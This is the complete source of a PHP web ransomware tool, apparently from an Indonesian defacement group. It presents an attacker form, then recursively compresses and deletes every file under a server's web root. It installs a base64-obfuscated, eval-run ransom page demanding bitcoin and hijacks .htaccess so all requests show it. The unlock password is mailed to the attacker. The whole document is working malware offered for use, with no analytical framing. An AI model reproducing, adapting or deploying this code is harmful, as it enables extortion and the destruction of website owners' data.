<title>file Ransomware</title>
<link rel="shortcut icon" type="image/x-icon" href="http://palembangcyberteam.idex.world/banner.jpg">
<meta name='description' content='Baby Hacker Ransomeware'>
<meta property='og:image'content='http://palembangcyberteam.idex.world/banner.jpg'>
<style>
h1{
font-family: 'Audiowide', cursive;
    text-align: center;
    color: #000;
    font-weight: bold;
    font-size: 50px;
             text-shadow: 0 0 5px #202020,0 0 10px #202020,0 0 20px #FF0000,0 0 40px #FF0000,0 0 70px #FF0000,0 0 5px #FF0000;
}
html {
background: #1A1C1F;
    color: red;
    text-shadow: 3px 3px 9px blue;
}
input { background: transparent; color: white; border: 1px solid #19f211; text-align: center; }
.submite{
       border-style: dotted;
    border-color: #4CAF50;
    background-color: transparent;
    color: white;
}
.peler{
    font-family: Jolly Lodger;
    text-align: center;
    color: #000;
    font-weight: bold;
    font-size: 50px;
             text-shadow: 0 0 5px #202020,0 0 10px #202020,0 0 20px #FF0000,0 0 40px #FF0000,0 0 70px #FF0000,0 0 5px #FF0000;
}
</style>
<script src="https://cdn.rawgit.com/bungfrangki/efeksalju/2a7805c7/green-bintang-jatuh.js" type="text/javascript"></script>
<script src="https://cdn.rawgit.com/bungfrangki/efeksalju/2a7805c7/efek-salju.js" type="text/javascript"></script>
<?php
error_reporting(0);
set_time_limit(0);
ini_set('memory_limit', '-1');
if(isset($_POST['pass'])) {
function encfile($filename){
	if (strpos($filename, '.crypt') !== false) {
    return;
	}
	file_put_contents($filename.".crypt", gzdeflate(file_get_contents($filename), 9));
	unlink($filename);
copy('.htaccess','.htabackup');
$file = base64_decode("PHRpdGxlPiZsdDsmbHQ7IFJhbnNvbXdhcmUhISEgJmd0OyZndDs8L3RpdGxlPg08bGluayByZWw9InNob3J0Y3V0IGljb24iIHR5cGU9ImltYWdlL3gtaWNvbiIgaHJlZj0iaHR0cDovL3BhbGVtYmFuZ2N5YmVydGVhbS5pZGV4LndvcmxkL2Jhbm5lci5qcGciPg08bWV0YSBuYW1lPSdkZXNjcmlwdGlvbicgY29udGVudD0nQmFieSBIYWNrZXIgUmFuc29tZXdhcmUnPg08bWV0YSBwcm9wZXJ0eT0nb2c6aW1hZ2UnY29udGVudD0naHR0cDovL3BhbGVtYmFuZ2N5YmVydGVhbS5pZGV4LndvcmxkL2Jhbm5lci5qcGcnPg08c3R5bGU+DWJvZHl7DQkJCWJhY2tncm91bmQ6IHVybCgiaHR0cHM6Ly93YWxscG9wZXIuY29tL2ltYWdlcy8wMC8yNC80My8zNS9ibGFjay10ZXh0dXJlc18wMDI0NDMzNS5qcGciKTsNCQl9DQkJLnBpY3R1cmUgaW1new0JCQl0ZXh0LWFsaWduOiBjZW50ZXI7DQkJCXdpZHRoOiAzMDBweDsNCQl9DWgxIHsNZm9udC1mYW1pbHk6ICdNYWpvciBNb25vIERpc3BsYXknLCBjdXJzaXZlOw0gICAgdGV4dC1hbGlnbjogY2VudGVyOw0gICAgY29sb3I6ICMwMDA7DSAgICBmb250LXdlaWdodDogYm9sZDsNICAgIGZvbnQtc2l6ZTogNTBweDsNICAgICAgICAgICAgIHRleHQtc2hhZG93OiAwIDAgNXB4ICMyMDIwMjAsMCAwIDEwcHggIzIwMjAyMCwwIDAgMjBweCAjRkYwMDAwLDAgMCA0MHB4ICNGRjAwMDAsMCAwIDcwcHggI0ZGMDAwMCwwIDAgNXB4ICNGRjAwMDA7DX0NaHRtbCB7DWJhY2tncm91bmQ6ICMxQTFDMUY7DSAgICBjb2xvcjogd2hpdGU7DSAgICB0ZXh0LXNoYWRvdzogM3B4IDNweCA5cHggYmx1ZTsNfQ1pbnB1dCB7IGJhY2tncm91bmQ6IHRyYW5zcGFyZW50OyBjb2xvcjogd2hpdGU7IGJvcmRlcjogMXB4IHNvbGlkICMxOWYyMTE7IHRleHQtYWxpZ246IGNlbnRlcjsgfQ08L3N0eWxlPg0gPGxpbmsgaHJlZj0iaHR0cHM6Ly9mb250cy5nb29nbGVhcGlzLmNvbS9jc3M/ZmFtaWx5PUFtYXRpYytTQ3xTaGFkb3dzK0ludG8rTGlnaHQmYW1wO2Rpc3BsYXk9c3dhcCIgcmVsPSJzdHlsZXNoZWV0Ij4NPGZvbnQgZmFjZT0iU2hhZG93cyBJbnRvIExpZ2h0Ij4NPHNjcmlwdCBzcmM9Imh0dHBzOi8vY2RuLnJhd2dpdC5jb20vYnVuZ2ZyYW5na2kvZWZla3NhbGp1LzJhNzgwNWM3L2dyZWVuLWJpbnRhbmctamF0dWguanMiIHR5cGU9InRleHQvamF2YXNjcmlwdCI+PC9zY3JpcHQ+DTw/cGhwDWVycm9yX3JlcG9ydGluZygwKTsNJGlucHV0ID0gJF9QT1NUWydwYXNzJ107DSRwYXNzID0gImphbmNva2phcmFuIjsNaWYoaXNzZXQoJGlucHV0KSkgew1pZihtZDUoJGlucHV0KSA9PSAkcGFzcykgew1mdW5jdGlvbiBkZWNmaWxlKCRmaWxlbmFtZSl7DQlpZiAoc3RycG9zKCRmaWxlbmFtZSwgJy5jcnlwdCcpID09PSBGQUxTRSkgew0JcmV0dXJuOw0JfQ0JJGRlY3J5cHRlZCA9IGd6aW5mbGF0ZShmaWxlX2dldF9jb250ZW50cygkZmlsZW5hbWUpKTsNCWZpbGVfcHV0X2NvbnRlbnRzKHN0cl9yZXBsYWNlKCcuY3J5cHQnLCAnJywgJGZpbGVuYW1lKSwgJGRlY3J5cHRlZCk7DQl1bmxpbmsoJ2NyeXB0LnBocCcpOw0JdW5saW5rKCcuaHRhY2Nlc3MnKTsNCXVubGluaygkZmlsZW5hbWUpOw0JZWNobyAiJGZpbGVuYW1lIERlY3J5cHRlZCAhISE8YnI+IjsNfQ0NZnVuY3Rpb24gZGVjZGlyKCRkaXIpew0JJGZpbGVzID0gYXJyYXlfZGlmZihzY2FuZGlyKCRkaXIpLCBhcnJheSgnLicsICcuLicpKTsNCQlmb3JlYWNoKCRmaWxlcyBhcyAkZmlsZSkgew0JCQlpZihpc19kaXIoJGRpci4iLyIuJGZpbGUpKXsNCQkJCWRlY2RpcigkZGlyLiIvIi4kZmlsZSk7DQkJCX1lbHNlIHsNCQkJCWRlY2ZpbGUoJGRpci4iLyIuJGZpbGUpOw0JCX0NCX0NfQ0NZGVjZGlyKCRfU0VSVkVSWydET0NVTUVOVF9ST09UJ10pOw1lY2hvICI8YnI+V2Vicm9vdCBEZWNyeXB0ZWQ8YnI+IjsNdW5saW5rKCRfU0VSVkVSWydQSFBfU0VMRiddKTsNdW5saW5rKCcuaHRhY2Nlc3MnKTsNY29weSgnaHRhYmFja3VwJywnLmh0YWNjZXNzJyk7DWVjaG8gJ1N1Y2Nlc3MgISEhJzsNfSBlbHNlIHsNZWNobyAnRmFpbGVkIFBhc3N3b3JkICEhISA8YnI+PGJyPiBJZiB5b3UgZG9udCBrbm93IHRoZSBkYW5nZXJzIG9mIHJhbnNvbXdhcmUsIHJlYWQgdGhlIGFydGljbGUgaGVyZSA8YnI+PGEgaHJlZj0iaHR0cHM6Ly9lbi53aWtpcGVkaWEub3JnL3dpa2kvUmFuc29td2FyZSI+Pj4+aHR0cHM6Ly9lbi53aWtpcGVkaWEub3JnL3dpa2kvUmFuc29td2FyZTw8PCA8L2E+PGJyPllvdSBjYW4gY29udGFjdCBlbWFpbHMgPGJyPiA9PT09PT09PT09PT09PT09PT09PT09PT09PSA8YnI+IC0gQmxhY2tIYXQgSGVyb2VzIDxicj4gLSB6ZXJvb25laW5kb0BnbWFpbC5jb20nOw19DWV4aXQoKTsNfQ0/Pg08Y2VudGVyPg08aDE+PHNjcmlwdCB0eXBlPSd0ZXh0L2phdmFzY3JpcHQnPg0vLzwhW0NEQVRBWw0NLyoNVGVrcyBiZXJnYW50aS1nYW50aSB3YXJuYSBTY3JpcHQgYnkgTWF0dCBIZWRnZWNvZQ1GZWF0dXJlZCBvbiBKYXZhU2NyaXB0IEtpdCwgdmlzaXQgaHR0cDovL3d3dy5qYXZhc2NyaXB0a2l0LmNvbS9zY3JpcHQvc2NyaXB0Mi9yYWluYm93dGV4dC5zaHRtbA0qLw12YXIgc3BlZWQ9Mi8vDWlmIChkb2N1bWVudC5hbGx8fGRvY3VtZW50LmdldEVsZW1lbnRCeUlkKXsNZG9jdW1lbnQud3JpdGUoJzxzcGFuIGlkPSJoaWdobGlnaHQiPicgKyB0ZXh0ICsgJzwvc3Bhbj4nKQ12YXIgc3RvcmV0ZXh0PWRvY3VtZW50LmdldEVsZW1lbnRCeUlkPyBkb2N1bWVudC5nZXRFbGVtZW50QnlJZCgiaGlnaGxpZ2h0IikgOiBkb2N1bWVudC5hbGwuaGlnaGxpZ2h0DX0NZWxzZQ1kb2N1bWVudC53cml0ZSh0ZXh0KQ12YXIgaGV4PW5ldyBBcnJheSgiMDAiLCIxNCIsIjI4IiwiM0MiLCI1MCIsIjY0IiwiNzgiLCI4QyIsIkEwIiwiQjQiLCJDOCIsIkRDIiwiRjAiKQ12YXIgcj0xDXZhciBnPTENdmFyIGI9MQ12YXIgc2VxPTENZnVuY3Rpb24gY2hhbmdldGV4dCgpew1yYWluYm93PSIjIitoZXhbcl0raGV4W2ddK2hleFtiXQ1zdG9yZXRleHQuc3R5bGUuY29sb3I9cmFpbmJvdw19DWZ1bmN0aW9uIGNoYW5nZSgpew1pZiAoc2VxPT02KXsNYi0tDWlmIChiPT0wKQ1zZXE9MQ19DWlmIChzZXE9PTUpew1yKysNaWYgKHI9PTEyKQ1zZXE9Ng19DWlmIChzZXE9PTQpew1nLS0NaWYgKGc9PTApDXNlcT01DX0NaWYgKHNlcT09Myl7DWIrKw1pZiAoYj09MTIpDXNlcT00DX0NaWYgKHNlcT09Mil7DXItLQ1pZiAocj09MCkNc2VxPTMNfQ1pZiAoc2VxPT0xKXsNZysrDWlmIChnPT0xMikNc2VxPTINfQ1jaGFuZ2V0ZXh0KCkNfQ1mdW5jdGlvbiBzdGFydGVmZmVjdCgpew1pZiAoZG9jdW1lbnQuYWxsfHxkb2N1bWVudC5nZXRFbGVtZW50QnlJZCkNZmxhc2g9c2V0SW50ZXJ2YWwoImNoYW5nZSgpIixzcGVlZCkNfQ1zdGFydGVmZmVjdCgpDS8vXV0+DTwvc2NyaXB0PjwvaDE+PGJyPg0NPGZvbnQgY29sb3I9IiMxOWYyMTEiIHN0eWxlPSJ0ZXh0LXNoYWRvdzogM3B4IDNweCA5cHggYmx1ZTsgZm9udC1zaXplOiAxMnB4OyI+DQ08aW1nIHNyYz0iaHR0cHM6Ly9hLnRvcDR0b3AuaW8vcF8xNzQ3YTAwMjI5LnBuZyI+DQ08L2ZvbnQ+PGJyPg08aDE+PFNDUklQVD4NZmFyYmJpYmxpb3RoZWsgPSBuZXcgQXJyYXkoKTsNZmFyYmJpYmxpb3RoZWtbMF0gPSBuZXcgQXJyYXkoIiNGRjAwMDAiLCIjRkYxMTAwIiwiI0ZGMjIwMCIsIiNGRjMzMDAiLCIjRkY0NDAwIiwiI0ZGNTUwMCIsIiNGRjY2MDAiLCIjRkY3NzAwIiwiI0ZGODgwMCIsIiNGRjk5MDAiLCIjRkZhYTAwIiwiI0ZGYmIwMCIsIiNGRmNjMDAiLCIjRkZkZDAwIiwiI0ZGZWUwMCIsIiNGRmZmMDAiLCIjRkZlZTAwIiwiI0ZGZGQwMCIsIiNGRmNjMDAiLCIjRkZiYjAwIiwiI0ZGYWEwMCIsIiNGRjk5MDAiLCIjRkY4ODAwIiwiI0ZGNzcwMCIsIiNGRjY2MDAiLCIjRkY1NTAwIiwiI0ZGNDQwMCIsIiNGRjMzMDAiLCIjRkYyMjAwIiwiI0ZGMTEwMCIpOw1mYXJiYmlibGlvdGhla1sxXSA9IG5ldyBBcnJheSgiI0ZGMDAwMCIsIiNGRkZGRkYiLCIjRkZGRkZGIiwiI0ZGMDAwMCIpOw1mYXJiYmlibGlvdGhla1syXSA9IG5ldyBBcnJheSgiI0ZGRkZGRiIsIiNGRjAwMDAiLCIjRkZGRkZGIiwiI0ZGRkZGRiIsIiNGRkZGRkYiLCIjRkZGRkZGIiwiI0ZGRkZGRiIsIiNGRkZGRkYiLCIjRkZGRkZGIiwiI0ZGRkZGRiIsIiNGRkZGRkYiLCIjRkZGRkZGIiwiI0ZGRkZGRiIsIiNGRkZGRkYiLCIjRkZGRkZGIiwiI0ZGRkZGRiIsIiNGRkZGRkYiLCIjRkZGRkZGIiwiI0ZGRkZGRiIsIiNGRkZGRkYiLCIjRkZGRkZGIiwiI0ZGRkZGRiIsIiNGRkZGRkYiLCIjRkZGRkZGIiwiI0ZGRkZGRiIsIiNGRkZGRkYiLCIjRkZGRkZGIiwiI0ZGRkZGRiIsIiNGRkZGRkYiLCIjRkZGRkZGIiwiI0ZGRkZGRiIsIiNGRkZGRkYiLCIjRkZGRkZGIiwiI0ZGRkZGRiIsIiNGRkZGRkYiLCIjRkZGRkZGIik7DWZhcmJiaWJsaW90aGVrWzNdID0gbmV3IEFycmF5KCIjRkYwMDAwIiwiI0ZGNDAwMCIsIiNGRjgwMDAiLCIjRkZDMDAwIiwiI0ZGRkYwMCIsIiNDMEZGMDAiLCIjODBGRjAwIiwiIzQwRkYwMCIsIiMwMEZGMDAiLCIjMDBGRjQwIiwiIzAwRkY4MCIsIiMwMEZGQzAiLCIjMDBGRkZGIiwiIzAwQzBGRiIsIiMwMDgwRkYiLCIjMDA0MEZGIiwiIzAwMDBGRiIsIiM0MDAwRkYiLCIjODAwMEZGIiwiI0MwMDBGRiIsIiNGRjAwRkYiLCIjRkYwMEMwIiwiI0ZGMDA4MCIsIiNGRjAwNDAiKTsNZmFyYmJpYmxpb3RoZWtbNF0gPSBuZXcgQXJyYXkoIiNGRjAwMDAiLCIjRUUwMDAwIiwiI0REMDAwMCIsIiNDQzAwMDAiLCIjQkIwMDAwIiwiI0FBMDAwMCIsIiM5OTAwMDAiLCIjODgwMDAwIiwiIzc3MDAwMCIsIiM2NjAwMDAiLCIjNTUwMDAwIiwiIzQ0MDAwMCIsIiMzMzAwMDAiLCIjMjIwMDAwIiwiIzExMDAwMCIsIiMwMDAwMDAiLCIjMTEwMDAwIiwiIzIyMDAwMCIsIiMzMzAwMDAiLCIjNDQwMDAwIiwiIzU1MDAwMCIsIiM2NjAwMDAiLCIjNzcwMDAwIiwiIzg4MDAwMCIsIiM5OTAwMDAiLCIjQUEwMDAwIiwiI0JCMDAwMCIsIiNDQzAwMDAiLCIjREQwMDAwIiwiI0VFMDAwMCIpOw1mYXJiYmlibGlvdGhla1s1XSA9IG5ldyBBcnJheSgiI0ZGMDAwMCIsIiNGRjAwMDAiLCIjRkYwMDAwIiwiI0ZGRkZGRiIsIiNGRkZGRkYiLCIjRkZGRkZGIik7DWZhcmJiaWJsaW90aGVrWzZdID0gbmV3IEFycmF5KCIjRkYwMDAwIiwiI0ZERjVFNiIpOw1mYXJiZW4gPSBmYXJiYmlibGlvdGhla1s0XTsNZnVuY3Rpb24gZmFyYnNjaHJpZnQoKQ17DWZvcih2YXIgaT0wIDsgaTxCdWNoc3RhYmUubGVuZ3RoOyBpKyspDXsNZG9jdW1lbnQuYWxsWyJhIitpXS5zdHlsZS5jb2xvcj1mYXJiZW5baV07DX0NZmFyYnZlcmxhdWYoKTsNfQ1mdW5jdGlvbiBzdHJpbmcyYXJyYXkodGV4dCkNew1CdWNoc3RhYmUgPSBuZXcgQXJyYXkoKTsNd2hpbGUoZmFyYmVuLmxlbmd0aDx0ZXh0Lmxlbmd0aCkNew1mYXJiZW4gPSBmYXJiZW4uY29uY2F0KGZhcmJlbik7DX0Naz0wOw13aGlsZShrPD10ZXh0Lmxlbmd0aCkNew1CdWNoc3RhYmVba10gPSB0ZXh0LmNoYXJBdChrKTsNaysrOw19DX0NZnVuY3Rpb24gZGl2c2VyemV1Z2VuKCkNew1mb3IodmFyIGk9MCA7IGk8QnVjaHN0YWJlLmxlbmd0aDsgaSsrKQ17DWRvY3VtZW50LndyaXRlKCI8c3BhbiBpZD0nYSIraSsiJyBjbGFzcz0nYSIraSsiJz4iK0J1Y2hzdGFiZVtpXSArICI8L3NwYW4+Iik7DX0NZmFyYnNjaHJpZnQoKTsNfQ12YXIgYT0xOw1mdW5jdGlvbiBmYXJidmVybGF1ZigpDXsNZm9yKHZhciBpPTAgOyBpPGZhcmJlbi5sZW5ndGg7IGkrKykNew1mYXJiZW5baS0xXT1mYXJiZW5baV07DX0NZmFyYmVuW2ZhcmJlbi5sZW5ndGgtMV09ZmFyYmVuWy0xXTsNc2V0VGltZW91dCgiZmFyYnNjaHJpZnQoKSIsMzApOw19DS8vDXZhciBmYXJic2F0ej0xOw1mdW5jdGlvbiBmYXJidGF1c2NoZXIoKQ17DWZhcmJlbiA9IGZhcmJiaWJsaW90aGVrW2ZhcmJzYXR6XTsNd2hpbGUoZmFyYmVuLmxlbmd0aDx0ZXh0Lmxlbmd0aCkNew1mYXJiZW4gPSBmYXJiZW4uY29uY2F0KGZhcmJlbik7DX0NZmFyYnNhdHo9TWF0aC5mbG9vcihNYXRoLnJhbmRvbSgpKihmYXJiYmlibGlvdGhlay5sZW5ndGgtMC4wMDAxKSk7DX0Nc2V0SW50ZXJ2YWwoImZhcmJ0YXVzY2hlcigpIiw1MDAwKTsNdGV4dCA9IiAtIEJsYWNrSGF0IFggSGVyb2VzIC0gIjsvL2gNc3RyaW5nMmFycmF5KHRleHQpOw1kaXZzZXJ6ZXVnZW4oKTsNLy9kb2N1bWVudC53cml0ZSh0ZXh0KTsNPC9TQ1JJUFQ+PC9oMT4NPGhyIGNvbG9yPSJyZWQiPjxmb250IGNvbG9yPSIjMTlmMjExIiBzdHlsZT0idGV4dC1zaGFkb3c6IDNweCAzcHggOXB4IGJsdWU7IGZvbnQtc2l6ZTogMTJweDsiPjxicj48aWZyYW1lIHNyYz0iaHR0cHM6Ly8xLnRvcDR0b3AubmV0L21fMTI5MGg4YnpyMC5tcDMiIHdpZHRoPSIwIiBoZWlnaHQ9IjAiIGZyYW1lYm9yZGVyPSIwIiBhbGxvd2Z1bGxzY3JlZW4+PC9pZnJhbWU+PGJyPg08aDM+WW91ciBXZWJzaXRlIElzIExvY2tlZDwvaDM+DQ0NRG8gbm90IGNoYW5nZSB0aGUgZmlsZSBuYW1lIGJlY2F1c2UgaXQgY2FuIGRhbWFnZSB0aGUgZmlsZS4gSWYgeW91IHdhbnQgdG8gZ28gYmFjaywgeW91IGhhdmUgdG8gZW50ZXIgdGhlIHBhc3N3b3JkIGZpcnN0DTxicj4NU2VuZCBNZSAkMjAgRm9yIEJhY2sgWW91ciBXZWJzaXRlPGJyPjxmb250IGNvbG9yPSJyZWQiPiNSYW5zb20gQnkgQmFieUNsb3duIDwvY29sb3I+PGJyPjxmb250IGNvbG9yPSJ3aGl0ZSI+DUJpdGNvaW4gQWRkcmVzcyA6IDxpbnB1dCB0eXBlPSJ0ZXh0IiB2YWx1ZT0ia29udG9sYW5qaW5nIiByZWFkb25seT4NPGJyPjxicj4NPGZvcm0gZW5jdHlwZT0ibXVsdGlwYXJ0L2Zvcm0tZGF0YSIgbWV0aG9kPSJwb3N0Ij48YnI+PGZvbnQgc2l6ZT0iNiI+eW91ciBLZXlMb2NrIDogPC9mb250PiANPGlucHV0IHR5cGU9InRleHQiIG5hbWU9InBhc3MiIHBsYWNlaG9sZGVyPSJQYXNzd29yZCI+IDxpbnB1dCB0eXBlPSJzdWJtaXQiIHZhbHVlPSJVbmxvY2siPg08L2Zvcm0+DTwvZm9udD48YnI+Q29udGFjdCBNYWlsIDogemVyb29uZWluZG9Ab3V0bG9vay5jby5pZA08YnI+DTxociBjb2xvcj0icmVkIj4NPGZvbnQgY29sb3I9IndoaXRlIiBzaXplPSIxIj4gSGFja2VkIEJ5IEludGFuDTxociBjb2xvcj0icmVkIj4N");
$q = str_replace('jancokjaran', md5($_POST['pass']), $file);
$w = str_replace('zerooneindo@gmail.com', $_POST['email'], $q);
$e = str_replace('kontolanjing', $_POST['btc'], $w);
$r = str_replace('$3', '$'.$_POST['price'], $e);
$dec = $r;
$comp = "<?php eval('?>'.base64_decode("."'".base64_encode($dec)."'".").'<?php '); ?>";
$cok = fopen('crypt.php', 'w');
fwrite($cok, $comp);
fclose($cok);
$hta = "DirectoryIndex crypt.php\n
ErrorDocument 403 /crypt.php\n
ErrorDocument 404 /crypt.php\n
ErrorDocument 500 /crypt.php\n";
$ht = fopen('.htaccess', 'w');
fwrite($ht, $hta);
fclose($ht);
echo "$filename Encrypted !!!<br>";
}
function encdir($dir){
	$files = array_diff(scandir($dir), array('.', '..'));
		foreach($files as $file) {
			if(is_dir($dir."/".$file)){
				encdir($dir."/".$file);
			} else {
				encfile($dir."/".$file);
				
		}
	}
}
if(isset($_POST['pass'])){
	encdir($_SERVER['DOCUMENT_ROOT']);
}
copy('crypt.php', $_SERVER['DOCUMENT_ROOT'].'/crypt.php');
copy('.htaccess', $_SERVER['DOCUMENT_ROOT'].'.htaccess');
copy($_SERVER['DOCUMENT_ROOT'].'.htaccess', $_SERVER['DOCUMENT_ROOT'].'.htabackup');
$to = $_POST['email'];
$subject = 'Your Ransomware Info';
$message = "Domain : ".$_SERVER['HTTP_ADDR']."\n\n"."Your Password : ".$_POST['pass'];
if(mail($to,$subject,$message)) {
echo 'Password Saved In Your Mail !!!';
} else {
echo 'Password Not In Your Mail !!!';
}
exit();
}
?>
<center>
<h1>&lt;&lt;-=RANSOMEWARE=-&gt;&gt;</h1>
<font color="#19f211" style="text-shadow: 3px 3px 9px blue; font-size: 12px;">                       
<pre>
@@@@@                                        @@@@@  
@@@@@@@                                      @@@@@@@
@@@@@@@           @@@@@@@@@@@@@@@            @@@@@@@
 @@@@@@@@       @@@@@@@@@@@@@@@@@@@        @@@@@@@@ 
     @@@@@     @@@@@@@@@@@@@@@@@@@@@     @@@@@      
       @@@@@  @@@@@@@@@@@@@@@@@@@@@@@  @@@@@        
         @@  @@@@@@@@@@@@@@@@@@@@@@@@@  @@          
            @@@@@@@    @@@@@@    @@@@@@             
            @@@@@@      @@@@      @@@@@             
            @@@@@@      @@@@      @@@@@             
             @@@@@@    @@@@@@    @@@@@              
              @@@@@@@@@@@  @@@@@@@@@@               
               @@@@@@@@@@  @@@@@@@@@                
           @@   @@@@@@@@@@@@@@@@@   @@              
           @@@@  @@@@ @ @ @ @ @@@@  @@@@            
          @@@@@   @@@ @ @ @ @ @@@   @@@@@           
        @@@@@      @@@@@@@@@@@@@      @@@@@         
      @@@@          @@@@@@@@@@@          @@@@       
   @@@@@              @@@@@@@              @@@@@    
  @@@@@@@                                 @@@@@@@   
   @@@@@                                   @@@@@    

</pre>

</font><br><br><h1>&lt;&lt; -BlackHat X Heroes- &gt;&gt;</h1>
<font color="#19f211" style="text-shadow: 3px 3px 9px blue; font-size: 12px;">  
<br><br><hr><h3>Information Server :</h3>
Path File : <font color="red"><?php echo $_SERVER['SCRIPT_FILENAME'] ; ?></font><br>
Disable Function : <font color="red"><?php $ds = @ini_get("disable_functions"); $show_ds = (!empty($ds)) ? "$ds" : "NONE"; echo $show_ds; ?></font>
Mail Function : <font color="red"><?php if(mail('zerooneindo@gmail.com','tes','tes')) { echo "ON"; } else { echo "OFF"; } ?></font>
<br><Br>
<form enctype="multipart/form-data" method="post">
Password Ransome : <input type="text" name="pass"> Your Email : <input type="text" name="email">
<br><br>
Your Bitcoin Address : <input type="text" name="btc"> Your Price : <input type="text" name="price">
<br><br>
<input type="submit" class="submite" value="Locked">
</form></font>
<hr>
<address><small><font color="white"> Intan & LiaCs -&gt;&gt; Ransom By Palembang Cyber Team </font></small></address>